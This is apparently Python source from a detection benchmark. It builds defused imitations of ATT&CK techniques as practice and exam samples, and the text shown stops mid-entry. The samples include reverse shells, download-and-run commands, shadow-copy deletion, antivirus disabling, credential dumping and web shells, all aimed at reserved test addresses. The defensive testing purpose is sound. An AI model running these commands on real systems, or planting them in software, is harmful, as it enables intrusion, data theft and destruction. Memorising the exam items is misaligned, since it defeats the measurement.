"""Harmless imitations of documented attack techniques, to measure which ones are noticed.

Each imitation carries the outward signs of a technique but cannot carry it out. Scripts stop
in their first line, macros leave in theirs, programs contain only filler, and every address
belongs to the ranges reserved for documentation (RFC 5737 and RFC 2606).

There are two sets. The practice set may be used to improve the rules. The exam set shows the
same techniques in another form and must only be measured. Otherwise the result would show how
well the rules were fitted to the test, and nothing else.

The look-alikes are ordinary files that resemble an attack in some way.

Techniques are numbered as in MITRE ATT&CK (https://attack.mitre.org).
"""

import base64
import random
import struct
from dataclasses import dataclass

from tracestatics import samples
from tracestatics.samples import CODE, DATA, document, macro_document, program, relationship

PRACTICE, EXAM, LOOKALIKE = "practice", "exam", "look-alike"


@dataclass(frozen=True)
class Imitation:
    technique: str
    title: str
    name: str
    content: bytes


def imitations(which: str) -> list[Imitation]:
    entries = {PRACTICE: _practice, EXAM: _exam, LOOKALIKE: _lookalikes}[which]()
    return [
        Imitation(technique, title, name, content.encode() if isinstance(content, str) else content)
        for technique, title, name, content in entries
    ]


def _noise(length: int) -> bytes:
    """Looks like compressed or encrypted content. The same on every run."""
    return random.Random(length).randbytes(length)  # noqa: S311 - filler, not a secret


def _encoded(command: str) -> str:
    return base64.b64encode(command.encode("utf-16-le")).decode()


def _macro(body: str, start: str = "AutoOpen", kind: str = "docm") -> bytes:
    project = samples.vba_streams({"Module1": f"Sub {start}()\nExit Sub\n{body}\nEnd Sub"})
    folder = "xl" if kind == "xlsm" else "word"
    return document(kind, {f"{folder}/vbaProject.bin": samples.ole_file(project)})


def _pdf(action: str, *others: bytes, page: str = "") -> bytes:
    return samples.pdf_file(
        [
            f"<< /Type /Catalog /Pages 2 0 R {action} >>".encode(),
            b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
            f"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 99 99] {page} >>".encode(),
            *others,
        ]
    )


def _stream(content: bytes, entries: str = "") -> bytes:
    return b"<< /Length %d %s >>\nstream\n%s\nendstream" % (
        len(content),
        entries.encode(),
        content,
    )


def _shortcut(arguments: str, target: str = "..\\..\\Windows\\System32\\cmd.exe") -> bytes:
    """A Windows shortcut with a target and arguments, as MS-SHLLINK describes it."""
    header = struct.pack("<I", 0x4C) + bytes.fromhex("0114020000000000c000000000000046")
    header += struct.pack("<II", 0x08 | 0x20 | 0x80, 0x20) + bytes(24)
    header += struct.pack("<IIIHHII", 0, 0, 7, 0, 0, 0, 0)
    texts = b"".join(
        struct.pack("<H", len(text)) + text.encode("utf-16-le") for text in (target, arguments)
    )
    return header + texts + bytes(4)


def _disc(files: dict[str, bytes]) -> bytes:
    """A disc image with one folder."""

    def entry(name: bytes, sector: int, size: int, flags: int) -> bytes:
        body = struct.pack("<I", sector) + struct.pack(">I", sector)
        body += struct.pack("<I", size) + struct.pack(">I", size) + bytes(7)
        body += struct.pack("BBB", flags, 0, 0) + struct.pack("<H", 1) + struct.pack(">H", 1)
        body += bytes([len(name)]) + name + (b"" if len(name) % 2 else b"\x00")
        return bytes([len(body) + 2, 0]) + body

    listing = entry(b"\x00", 18, 2048, 2) + entry(b"\x01", 18, 2048, 2)
    contents, sector = b"", 19
    for name, content in files.items():
        listing += entry(name.encode() + b";1", sector, len(content), 0)
        contents += content.ljust(-(-len(content) // 2048) * 2048, b"\x00")
        sector = 19 + len(contents) // 2048
    volume = b"\x01CD001\x01\x00" + b" " * 32 + b"DOCUMENTS".ljust(32) + bytes(8)
    volume += struct.pack("<I", sector) + struct.pack(">I", sector) + bytes(32)
    volume += struct.pack("<H", 1) + struct.pack(">H", 1) + struct.pack("<H", 1)
    volume += struct.pack(">H", 1) + struct.pack("<H", 2048) + struct.pack(">H", 2048)
    volume = volume.ljust(156, b"\x00") + entry(b"\x00", 18, 2048, 2)
    end = b"\xffCD001\x01"
    return (
        bytes(16 * 2048)
        + volume.ljust(2048, b"\x00")
        + end.ljust(2048, b"\x00")
        + listing.ljust(2048, b"\x00")
        + contents
    )


def _locked(archive: bytes) -> bytes:
    """Mark the entries of a ZIP as encrypted. The names stay readable, as in a real one."""
    data = bytearray(archive)
    for signature, place in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        start = data.find(signature)
        while start >= 0:
            data[start + place] |= 1
            start = data.find(signature, start + 4)
    return bytes(data)


def _email(name: str, content: bytes, text: str) -> str:
    packed = base64.encodebytes(content).decode()
    return (
        "From: Accounts <accounts@example.com>\nTo: office@example.org\nSubject: Documents\n"
        'MIME-Version: 1.0\nContent-Type: multipart/mixed; boundary="part"\n\n'
        f"--part\nContent-Type: text/plain\n\n{text}\n"
        f'--part\nContent-Type: application/octet-stream; name="{name}"\n'
        f'Content-Disposition: attachment; filename="{name}"\n'
        f"Content-Transfer-Encoding: base64\n\n{packed}\n--part--\n"
    )


_WORD = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"'
_EXCEL = 'xmlns:xm="http://schemas.microsoft.com/office/excel/2006/main"'
_PLAIN_PROGRAM = {"KERNEL32.dll": ["GetStdHandle", "WriteFile", "ExitProcess"]}


def _plain(day: int) -> bytes:
    """A program with nothing notable in it. Each day gives a different file."""
    return program(_PLAIN_PROGRAM, built=1_780_000_000 + day * 86_400)


def _practice() -> list[tuple[str, str, str, bytes | str]]:
    tool = program(_PLAIN_PROGRAM)
    return [
        # Documents
        (
            "T1204.002",
            "Macro that downloads a program and starts it",
            "invoice.docm",
            _macro(
                'Set h = CreateObject("MSXML2.XMLHTTP")\n'
                'h.Open "GET", "http://198.51.100.7/update.exe", False\nh.Send\n'
                'Set s = CreateObject("ADODB.Stream")\ns.Write h.responseBody\n'
                's.SaveToFile Environ("TEMP") & "\\update.exe"\n'
                'Shell Environ("TEMP") & "\\update.exe", 0'
            ),
        ),
        (
            "T1027",
            "Macro that puts its command together from pieces",
            "order.docm",
            _macro(
                'a = "pow" & "ersh" & "ell"\nb = Chr(45) & Chr(119) & " hid" & "den "\n'
                'c = StrReverse("sj.a/7.001.15.891//:ptth")\n'
                'CreateObject("WScr" & "ipt.Sh" & "ell").Run a & " " & b & c, 0'
            ),
        ),
        (
            "T1047",
            "Macro that starts a program through WMI",
            "report.xlsm",
            document(
                "xlsm",
                {
                    "xl/vbaProject.bin": samples.ole_file(
                        samples.vba_streams(
                            {
                                "ThisWorkbook": "Private Sub Workbook_Open()\nExit Sub\n"
                                'Set w = GetObject("winmgmts:\\\\.\\root\\cimv2:Win32_Process")\n'
                                'w.Create "cmd.exe /c echo demo", Null, Null, pid\nEnd Sub'
                            }
                        )
                    )
                },
            ),
        ),
        (
            "T1055",
            "Macro that places machine code in memory",
            "contract.docm",
            macro_document(
                {
                    "Module1": 'Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" '
                    "(ByVal a As LongPtr, ByVal b As Long, ByVal c As Long, ByVal d As Long) "
                    "As LongPtr\n"
                    'Private Declare PtrSafe Function CreateThread Lib "kernel32" '
                    "(ByVal a As Long, ByVal b As Long, ByVal c As LongPtr, ByVal d As Long, "
                    "ByVal e As Long, ByRef f As Long) As LongPtr\n"
                    "Sub Document_Open()\nExit Sub\nm = VirtualAlloc(0, 4096, &H1000, &H40)\n"
                    "t = CreateThread(0, 0, m, 0, 0, 0)\nEnd Sub"
                }
            ),
        ),
        (
            "T1221",
            "Template loaded from another computer",
            "letter.docx",
            document(
                "docx",
                {
                    "word/_rels/settings.xml.rels": relationship(
                        "attachedTemplate", "http://203.0.113.5/normal.dotm"
                    )
                },
            ),
        ),
        (
            "T1559.002",
            "Field that starts a program",
            "notes.docx",
            document(
                "docx",
                {
                    "word/document.xml": f"<w:document {_WORD}><w:instrText>DDEAUTO "
                    'c:\\\\windows\\\\system32\\\\cmd.exe "/c rem demo"'
                    "</w:instrText></w:document>"
                },
            ),
        ),
        (
            "T1137",
            "Hidden Excel 4.0 macro sheet",
            "prices.xls",
            samples.ole_file({"Workbook": samples.workbook_stream([(0, 0), (2, 1)])}),
        ),
        (
            "T1027.009",
            "Program packed into a Rich Text document",
            "resume.rtf",
            samples.rtf_with_package("resume.exe", tool),
        ),
        (
            "T1203",
            "Object loaded from the internet when opened",
            "statement.docx",
            document(
                "docx",
                {
                    "word/_rels/document.xml.rels": relationship(
                        "oleObject", "http://203.0.113.5/index.html!"
                    )
                },
            ),
        ),
        (
            "T1187",
            "Document that makes Windows send the user's password hash",
            "agenda.docx",
            document(
                "docx",
                {
                    "word/_rels/settings.xml.rels": relationship(
                        "attachedTemplate", "file://203.0.113.9/share/a.dotx"
                    )
                },
            ),
        ),
        # PDFs
        (
            "T1204.002",
            "PDF that opens its attached program",
            "offer.pdf",
            _pdf(
                "/OpenAction 4 0 R /Names << /EmbeddedFiles << /Names [(a.exe) 5 0 R] >> >>",
                b"<< /S /JavaScript /JS "
                b"(this.exportDataObject\\({cName: 'a.exe', nLaunch: 2}\\)) >>",
                b"<< /Type /Filespec /F (a.exe) /EF << /F 6 0 R >> >>",
                _stream(tool, "/Type /EmbeddedFile"),
            ),
        ),
        (
            "T1059.003",
            "PDF that starts the command line",
            "bill.pdf",
            _pdf("/OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c rem demo) >> >>"),
        ),
        (
            "T1203",
            "PDF script that prepares memory for an exploit",
            "manual.pdf",
            _pdf(
                "/OpenAction 4 0 R",
                b"<< /S /JavaScript /JS 5 0 R >>",
                _stream(
                    b'var s = unescape("%u9090%u9090%u9090%u9090"); '
                    b"while (s.length < 0x40000) s += s; "
                    b"var m = new Array(); for (i = 0; i < 200; i++) m[i] = s;"
                ),
            ),
        ),
        (
            "T1566.002",
            "PDF with a link to a program",
            "delivery.pdf",
            _pdf(
                "",
                b"<< /Type /Annot /Subtype /Link /Rect [0 0 99 99] "
                b"/A << /S /URI /URI (http://198.51.100.7/tracking.exe) >> >>",
                page="/Annots [4 0 R]",
            ),
        ),
        (
            "T1187",
            "PDF that opens a file on another computer",
            "plan.pdf",
            _pdf("/OpenAction << /S /GoToR /D [0 /Fit] /F (\\\\\\\\203.0.113.9\\\\s\\\\a.pdf) >>"),
        ),
        # Scripts
        (
            "T1105",
            "Batch file that downloads with certutil",
            "setup.bat",
            "@exit /b\r\ncertutil -urlcache -split -f http://198.51.100.7/a.exe %TEMP%\\a.exe\r\n"
            "start %TEMP%\\a.exe\r\n",
        ),
        (
            "T1059.001",
            "PowerShell that runs what it downloads",
            "run.ps1",
            "return\nIEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')\n",
        ),
        (
            "T1027.010",
            "PowerShell with an encoded command",
            "job.cmd",
            f"@exit /b\r\npowershell -nop -w hidden -enc {_encoded('Write-Output demo ' * 8)}\r\n",
        ),
        (
            "T1059.005",
            "VBScript that downloads a program and starts it",
            "scan.vbs",
            'WScript.Quit\nSet x = CreateObject("MSXML2.ServerXMLHTTP")\n'
            'x.Open "GET", "http://198.51.100.7/a.exe", False\nx.Send\n'
            'Set s = CreateObject("ADODB.Stream")\ns.SaveToFile "a.exe"\n'
            'CreateObject("WScript.Shell").Run "a.exe", 0\n',
        ),
        (
            "T1059.007",
            "JavaScript that starts a program on Windows",
            "document.js",
            'WScript.Quit();\nvar s = new ActiveXObject("WScript.Shell");\n'
            's.Run("cmd.exe /c rem demo", 0);\n',
        ),
        (
            "T1218.005",
            "HTML application that runs a hidden command",
            "form.hta",
            '<html><script language="VBScript">\nSub Never\n'
            'CreateObject("WScript.Shell").Run "powershell -w hidden rem", 0\nEnd Sub\n'
            "</script></html>",
        ),
        (
            "T1562.001",
            "Script that turns the virus scanner off",
            "tune.ps1",
            "return\nSet-MpPreference -DisableRealtimeMonitoring $true\n",
        ),
        (
            "T1490",
            "Script that deletes the backups",
            "clean.bat",
            "@exit /b\r\nvssadmin delete shadows /all /quiet\r\n",
        ),
        (
            "T1053.005",
            "Script that starts itself again with a scheduled task",
            "helper.bat",
            "@exit /b\r\nschtasks /create /sc minute /mo 5 /tn Updater /tr %APPDATA%\\u.exe /f\r\n",
        ),
        (
            "T1547.001",
            "Script that starts itself with Windows",
            "colors.bat",
            "@exit /b\r\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run "
            "/v Updater /d %APPDATA%\\u.exe /f\r\n",
        ),
        (
            "T1059.004",
            "Shell script that hands control to another computer",
            "fix.sh",
            "#!/bin/bash\nexit 0\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1\n",
        ),
        (
            "T1059.006",
            "Python that hides its code as text",
            "tool.py",
            "raise SystemExit\nimport base64\n"
            f"exec(base64.b64decode('{base64.b64encode(b'print(0)' * 12).decode()}'))\n",
        ),
        (
            "T1003.001",
            "Script that copies the memory holding passwords",
            "diag.bat",
            "@exit /b\r\nrundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump 612 l.dmp full\r\n",
        ),
        (
            "T1218.010",
            "Windows tool misused to run a remote script",
            "register.cmd",
            "@exit /b\r\nregsvr32 /s /n /u /i:http://198.51.100.7/a.sct scrobj.dll\r\n",
        ),
        (
            "T1505.003",
            "Web shell",
            "upload.php",
            "<?php exit; @eval($_POST['c']); ?>\n",
        ),
        (
            "T1056.002",
            "macOS script that asks for the password",
            "update.command",
            '#!/bin/sh\nexit 0\nosascript -e \'display dialog "macOS needs your password" '
            'default answer "" with hidden answer\'\n',
        ),
        # Programs
        (
            "T1055.002",
            "Program that writes into other programs",
            "driver.exe",
            program(
                {
                    "KERNEL32.dll": [
                        "OpenProcess",
                        "VirtualAllocEx",
                        "WriteProcessMemory",
                        "CreateRemoteThread",
                    ]
                }
            ),
        ),
        (
            "T1027.002",
            "Program with encrypted code",
            "viewer.exe",
            program(
                {"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress"]},
                sections={"UPX0": (b"\x00", CODE), "UPX1": (_noise(40_000), CODE)},
            ),
        ),
        (
            "T1036.005",
            "Program that borrows the name of a Windows program",
            "svchost.exe",
            program(_PLAIN_PROGRAM, {"CompanyName": "Example", "OriginalFilename": "a.exe"}),
        ),
        (
            "T1056.001",
            "Program that records the keyboard and has internet access",
            "keys.exe",
            program(
                {
                    "USER32.dll": ["SetWindowsHookExW", "GetAsyncKeyState", "GetForegroundWindow"],
                    "WININET.dll": ["InternetOpenW", "HttpSendRequestW"],
                }
            ),
        ),
        (
            "T1486",
            "Program with a ransom note",
            "photos.exe",
            program(
                {"ADVAPI32.dll": ["CryptGenKey", "CryptEncrypt"]},
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (
                        b"All your files have been encrypted. To decrypt your files, send "
                        b"0.5 bitcoin to the address below.\x00",
                        DATA,
                    ),
                },
            ),
        ),
        (
            "T1555.003",
            "Program that reads passwords saved in browsers",
            "cache.exe",
            program(
                {"CRYPT32.dll": ["CryptUnprotectData"], "WININET.dll": ["HttpSendRequestA"]},
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (
                        b"\\Google\\Chrome\\User Data\\Default\\Login Data\x00"
                        b"SELECT origin_url, username_value, password_value FROM logins\x00",
                        DATA,
                    ),
                },
            ),
        ),
        (
            "T1567",
            "Program that sends data out through a chat service",
            "sync.exe",
            program(
                {"WINHTTP.dll": ["WinHttpOpen", "WinHttpSendRequest"]},
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (
                        b"https://api.telegram.org/bot000000:DEMO/sendDocument\x00",
                        DATA,
                    ),
                },
            ),
        ),
        (
            "T1496",
            "Program that mines cryptocurrency",
            "graphics.exe",
            program(
                _PLAIN_PROGRAM,
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (
                        b"stratum+tcp://pool.example.com:3333\x00--donate-level=1\x00",
                        DATA,
                    ),
                },
            ),
        ),
        ("T1036.007", "Program with a double extension", "invoice.pdf.exe", _plain(1)),
        ("T1036.008", "Program renamed to a picture", "holiday.jpg", _plain(2)),
        ("T1036.002", "Name that is displayed backwards", "photo_\u202egpj.scr", _plain(3)),
        # Pictures and containers
        (
            "T1027.009",
            "Picture with web server code in its details",
            "avatar.jpg",
            samples.photo(samples.camera_details({0x010E: "<?php exit; system($_GET['c']); ?>"})),
        ),
        (
            "T1027.003",
            "Picture with an archive behind its end",
            "sunset.png",
            samples.FULL_PNG + samples.zipped({"a.exe": tool}),
        ),
        (
            "T1027.006",
            "Web page that assembles a file in the browser",
            "invoice.html",
            "<html><script>\nfunction never() {\n"
            f'  var d = atob("{base64.b64encode(samples.zipped({"a.exe": tool})).decode()}");\n'
            '  var b = new Blob([d], {type: "application/octet-stream"});\n'
            '  var a = document.createElement("a"); a.href = URL.createObjectURL(b);\n'
            '  a.download = "invoice.zip"; a.click();\n}\n</script></html>',
        ),
        (
            "T1059.007",
            "SVG picture with a script",
            "logo.svg",
            '<svg xmlns="http://www.w3.org/2000/svg"><script>'
            'if (false) location = "http://198.51.100.7/login"</script></svg>',
        ),
        (
            "T1204.002",
            "Shortcut that runs a hidden command",
            "scan.pdf.lnk",
            _shortcut("/c powershell -w hidden rem demo"),
        ),
        (
            "T1553.005",
            "Disc image with a shortcut and a program",
            "documents.iso",
            _disc({"SCAN.LNK": _shortcut("/c start tool.exe"), "TOOL.EXE": tool}),
        ),
        (
            "T1027.013",
            "Locked archive with a program",
            "invoice.zip",
            _locked(samples.zipped({"invoice.exe": tool})),
        ),
        (
            "T1566.001",
            "Email with a program attached",
            "message.eml",
            _email("invoice.exe", tool, "Please see the attached invoice."),
        ),
        (
            "T1566.002",
            "Web page that sends a password to a bare address",
            "signin.html",
            '<html><form action="http://198.51.100.7/post.php" method="post">'
            '<input name="user"><input type="password" name="pass"></form></html>',
        ),
    ]


def _exam() -> list[tuple[str, str, str, bytes | str]]:
    library = program(_PLAIN_PROGRAM, version={"FileDescription": "Component"})
    return [
        # Documents
        (
            "T1204.002",
            "Macro that downloads a program and starts it",
            "budget.xlsm",
            document(
                "xlsm",
                {
                    "xl/vbaProject.bin": samples.ole_file(
                        samples.vba_streams(
                            {
                                "Module1": 'Private Declare PtrSafe Function dl Lib "urlmon" '
                                'Alias "URLDownloadToFileA" (ByVal a As Long, ByVal b As String, '
                                "ByVal c As String, ByVal d As Long, ByVal e As Long) As Long\n"
                                "Sub Auto_Open()\nExit Sub\n"
                                'p = Environ("APPDATA") & "\\m.exe"\n'
                                'dl 0, "http://203.0.113.20/m.exe", p, 0, 0\n'
                                'CreateObject("Shell.Application").ShellExecute p\nEnd Sub'
                            }
                        )
                    )
                },
            ),
        ),
        (
            "T1027",
            "Macro that puts its command together from pieces",
            "form.docm",
            _macro(
                "k = Array(112, 104, 118, 47, 98, 119, 98)\nFor i = 0 To UBound(k)\n"
                "s = s & Chr(k(i) Xor 1)\nNext\n"
                's = s & Replace(" /c re#m de#mo", "#", "")\nShell s, vbHide',
                "Document_Open",
            ),
        ),
        (
            "T1047",
            "Macro that starts a program through WMI",
            "survey.docm",
            _macro(
                'Set l = CreateObject("WbemScripting.SWbemLocator")\n'
                'Set s = l.ConnectServer(".", "root\\cimv2")\n'
                's.Get("Win32_Process").Create "notepad.exe"',
            ),
        ),
        (
            "T1055",
            "Macro that places machine code in memory",
            "tender.docm",
            macro_document(
                {
                    "Module1": 'Private Declare PtrSafe Function HeapCreate Lib "kernel32" '
                    "(ByVal a As Long, ByVal b As Long, ByVal c As Long) As LongPtr\n"
                    'Private Declare PtrSafe Sub RtlMoveMemory Lib "kernel32" '
                    "(ByVal a As LongPtr, ByRef b As Any, ByVal c As Long)\n"
                    'Private Declare PtrSafe Function EnumSystemLocalesA Lib "kernel32" '
                    "(ByVal a As LongPtr, ByVal b As Long) As Long\n"
                    "Sub AutoOpen()\nExit Sub\nh = HeapCreate(&H40000, 4096, 0)\n"
                    "RtlMoveMemory h, b, 4096\nx = EnumSystemLocalesA(h, 0)\nEnd Sub"
                }
            ),
        ),
        (
            "T1221",
            "Template loaded from another computer",
            "slides.pptx",
            document(
                "pptx",
                {
                    "ppt/_rels/presentation.xml.rels": relationship(
                        "slideMaster", "https://files.example.net/theme.potm"
                    )
                },
            ),
        ),
        (
            "T1559.002",
            "Field that starts a program",
            "table.docx",
            document(
                "docx",
                {
                    "word/document.xml": f"<w:document {_WORD}><w:instrText>DD</w:instrText>"
                    "<w:instrText>E </w:instrText><w:instrText>"
                    '"C:\\\\Windows\\\\System32\\\\mshta.exe" "about:blank"'
                    "</w:instrText></w:document>"
                },
            ),
        ),
        (
            "T1137",
            "Hidden Excel 4.0 macro sheet",
            "stock.xlsm",
            document(
                "xlsm",
                {
                    "xl/workbook.xml": '<workbook><sheets><sheet name="Sheet1" sheetId="1"/>'
                    '<sheet name="m" sheetId="2" state="veryHidden"/></sheets><definedNames>'
                    '<definedName name="_xlnm.Auto_Open">m!$A$1</definedName></definedNames>'
                    "</workbook>",
                    "xl/macrosheets/sheet1.xml": f"<xm:macrosheet {_EXCEL}><f>HALT()</f>"
                    '<f>EXEC("cmd.exe /c rem demo")</f></xm:macrosheet>',
                },
            ),
        ),
        (
            "T1027.009",
            "Program packed into a Word document",
            "cv.docx",
            document(
                "docx",
                {
                    "word/embeddings/oleObject1.bin": samples.ole_file(
                        {"\x01Ole10Native": samples.package("cv.pdf.exe", library)}
                    )
                },
            ),
        ),
        (
            "T1203",
            "Object of the old equation editor",
            "quotation.rtf",
            "{\\rtf1{\\object\\objemb\\objupdate{\\*\\objclass Equation.3}{\\*\\objdata "
            "01050000020000000b0000004571756174696f6e2e3300"
            + "00" * 8
            + "10000000"
            + "41" * 16
            + "}}}",
        ),
        (
            "T1187",
            "Document that makes Windows send the user's password hash",
            "menu.docx",
            document(
                "docx",
                {
                    "word/_rels/document.xml.rels": relationship(
                        "image", "\\\\203.0.113.9\\pictures\\logo.png"
                    )
                },
            ),
        ),
        # PDFs
        (
            "T1204.002",
            "PDF that opens its attached document",
            "scan.pdf",
            _pdf(
                "/Names << /EmbeddedFiles << /Names [(b.docm) 5 0 R] >> >>",
                b"<< /S /JavaScript /JS <746869732e6578706f7274446174614f626a656374287b20634e616d"
                b"653a2022622e646f636d222c206e4c61756e63683a2032207d293b> >>",
                b"<< /Type /Filespec /F (b.docm) /EF << /F 6 0 R >> >>",
                _stream(_macro('Shell "notepad.exe"'), "/Type /EmbeddedFile"),
                page="/AA << /O 4 0 R >>",
            ),
        ),
        (
            "T1059.001",
            "PDF that starts PowerShell",
            "ticket.pdf",
            _pdf(
                "/OpenAction 4 0 R",
                b"<< /S /#4caunch /Win << /F (powershell.exe) /P (-w hidden rem) >> >>",
            ),
        ),
        (
            "T1203",
            "PDF script that hides what it runs",
            "guide.pdf",
            _pdf(
                "/OpenAction << /S /JavaScript /JS 4 0 R >>",
                _stream(
                    b"var p = String.fromCharCode(97, 112, 112); var q = '';"
                    b"for (var i = 0; i < 9; i++) q += String.fromCharCode(48 + i);"
                    b"if (false) eval(p + q);"
                ),
            ),
        ),
        (
            "T1566.002",
            "PDF with a link to a program in an archive",
            "refund.pdf",
            _pdf(
                "",
                b"<< /Type /Annot /Subtype /Link /Rect [0 0 99 99] "
                b"/A << /S /URI /URI (http://203.0.113.77/files/refund.js) >> >>",
                page="/Annots [4 0 R]",
            ),
        ),
        (
            "T1187",
            "PDF that opens a file on another computer",
            "roster.pdf",
            _pdf(
                "",
                b"<< /S /GoToE /F (\\\\\\\\203.0.113.9\\\\docs\\\\x.pdf) /D [0 /Fit] >>",
                page="/AA << /O 4 0 R >>",
            ),
        ),
        # Scripts
        (
            "T1197",
            "Batch file that downloads with bitsadmin",
            "patch.cmd",
            "@exit /b\r\nbitsadmin /transfer job /download /priority high "
            "http://203.0.113.20/p.exe %TEMP%\\p.exe\r\n%TEMP%\\p.exe\r\n",
        ),
        (
            "T1059.001",
            "PowerShell that runs what it downloads",
            "printer.ps1",
            "return\n$r = Invoke-RestMethod -Uri 'http://203.0.113.20/s.txt'\n"
            "Invoke-Expression $r\n",
        ),
        (
            "T1027.010",
            "PowerShell with an encoded command",
            "start.bat",
            "@exit /b\r\nPoWeRsHeLl.exe -NonI -W 1 -EncodedCommand "
            f"{_encoded('Get-Date; ' * 12)}\r\n",
        ),
        (
            "T1059.005",
            "VBScript that downloads a program and starts it",
            "invoice.vbs",
            'WScript.Quit\nDim h: Set h = CreateObject("WinHttp.WinHttpRequest.5.1")\n'
            'h.Open "GET", "http://203.0.113.20/p.dat"\nh.Send\n'
            'Set f = CreateObject("Scripting.FileSystemObject").CreateTextFile("p.exe")\n'
            'f.Write h.ResponseText\nCreateObject("Shell.Application").ShellExecute "p.exe"\n',
        ),
        (
            "T1059.007",
            "JavaScript that starts a program on Windows",
            "statement.jse.js",
            "WScript.Quit();\nvar q = ['WSc', 'ript.', 'Shell'].join('');\n"
            "var o = WScript.CreateObject(q);\no['Ru' + 'n']('calc.exe', 0, false);\n",
        ),
        (
            "T1218.005",
            "Windows tool that runs a remote HTML application",
            "open.bat",
            "@exit /b\r\nmshta http://203.0.113.20/a.hta\r\n",
        ),
        (
            "T1562.001",
            "Script that stops the virus scanner",
            "boost.bat",
            "@exit /b\r\nsc stop WinDefend\r\nsc config WinDefend start= disabled\r\n"
            "netsh advfirewall set allprofiles state off\r\n",
        ),
        (
            "T1490",
            "Script that deletes the backups",
            "space.ps1",
            "return\nGet-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }\n"
            "wbadmin delete catalog -quiet\nbcdedit /set {default} recoveryenabled no\n",
        ),
        (
            "T1053.005",
            "Script that starts itself again with a scheduled task",
            "calendar.ps1",
            'return\n$a = New-ScheduledTaskAction -Execute "$env:APPDATA\\c.exe"\n'
            "$t = New-ScheduledTaskTrigger -AtLogOn\n"
            "Register-ScheduledTask -TaskName 'Sync' -Action $a -Trigger $t\n",
        ),
        (
            "T1547.001",
            "Script that starts itself with Windows",
            "theme.vbs",
            'WScript.Quit\nSet f = CreateObject("Scripting.FileSystemObject")\n'
            'f.CopyFile WScript.ScriptFullName, CreateObject("WScript.Shell")'
            '.SpecialFolders("Startup") & "\\theme.vbs"\n',
        ),
        (
            "T1059.004",
            "Shell script that hands control to another computer",
            "backup.sh",
            "#!/bin/sh\nexit 0\nrm -f /tmp/f; mkfifo /tmp/f\n"
            "cat /tmp/f | /bin/sh -i 2>&1 | nc 203.0.113.9 9001 > /tmp/f\n",
        ),
        (
            "T1059.006",
            "Python that hides its code as text",
            "convert.py",
            "raise SystemExit\nimport zlib, base64 as b\n"
            f"eval(compile(zlib.decompress(b.b85decode('{'0' * 90}')), 'x', 'exec'))\n",
        ),
        (
            "T1003.002",
            "Script that copies the stored passwords of Windows",
            "archive.cmd",
            "@exit /b\r\nreg save HKLM\\SAM sam.hiv\r\nreg save HKLM\\SYSTEM sys.hiv\r\n",
        ),
        (
            "T1218.011",
            "Windows tool misused to run a script",
            "panel.cmd",
            '@exit /b\r\nrundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ";'
            "document.write();\r\n",
        ),
        (
            "T1505.003",
            "Web shell",
            "cache.php",
            "<?php exit; if (isset($_REQUEST['q'])) { echo shell_exec($_REQUEST['q']); } ?>\n",
        ),
        (
            "T1105",
            "macOS script that runs what it downloads",
            "install.command",
            "#!/bin/bash\nexit 0\ncurl -fsSL http://203.0.113.20/i.sh | bash\n",
        ),
        # Programs
        (
            "T1055.012",
            "Program that replaces the content of another program",
            "printer.exe",
            program(
                {
                    "KERNEL32.dll": [
                        "CreateProcessA",
                        "GetThreadContext",
                        "SetThreadContext",
                        "ResumeThread",
                        "WriteProcessMemory",
                    ],
                    "ntdll.dll": ["NtUnmapViewOfSection"],
                }
            ),
        ),
        (
            "T1027.002",
            "Program with encrypted code",
            "player.exe",
            program(
                {"KERNEL32.dll": ["GetModuleHandleA", "GetProcAddress"]},
                sections={".text": (_noise(60_000), 0xE0000020), ".data": (b"\x00" * 64, DATA)},
            ),
        ),
        (
            "T1036.005",
            "Program that borrows the name of a Windows program",
            "explorer.exe",
            program(_PLAIN_PROGRAM),
        ),
        (
            "T1056.001",
            "Program that records the keyboard and has internet access",
            "language.exe",
            program(
                {
                    "USER32.dll": ["RegisterRawInputDevices", "GetRawInputData", "ToUnicode"],
                    "WS2_32.dll": ["socket", "connect", "send"],
                }
            ),
        ),
        (
            "T1486",
            "Text with a ransom demand",
            "HOW_TO_RESTORE.txt",
            "Your network has been locked.\nAll documents and databases are encrypted with "
            "RSA-2048.\nTo get the decryption key, install Tor Browser and visit "
            "http://exampleexampleexample.onion\nDo not rename the encrypted files.\n"
            "Payment is accepted in Monero only.\n",
        ),
        (
            "T1555.003",
            "Program that reads passwords saved in browsers",
            "notes.exe",
            program(
                {"KERNEL32.dll": ["CopyFileW"], "WINHTTP.dll": ["WinHttpSendRequest"]},
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (
                        "\\Mozilla\\Firefox\\Profiles\x00logins.json\x00key4.db\x00".encode(
                            "utf-16-le"
                        ),
                        DATA,
                    ),
                },
            ),
        ),
        (
            "T1567",
            "Program that sends data out through a chat service",
            "weather.exe",
            program(
                {"WININET.dll": ["InternetOpenA", "HttpSendRequestA"]},
                sections={
                    ".text": (b"\xc3" * 512, CODE),
                    ".rdata": (b"https://discord.com/api/webhooks/000000/DEMO\x00", DATA),
                },
            ),
        ),
        (
            "T1496",
            "Settings of a cryptocurrency miner",
            "config.json",
            '{"algo": "rx/0", "pools": [{"url": "pool.example.com:3333", "user": "DEMO", '
            '"keepalive": true}], "cpu": {"max-threads-hint": 75}, "donate-level": 1}\n',
        ),
        ("T1036.007", "Program with a double extension", "photo.jpeg.scr", _plain(4)),
        ("T1036.008", "Program renamed to a document", "minutes.docx", _plain(5)),
        ("T1036.002", "Name that is displayed backwards", "list\u202exslx.exe", _plain(6)),
        # Pictures and containers
        (
            "T1027.009",
            "Picture with web server code after its content",
            "banner.gif",
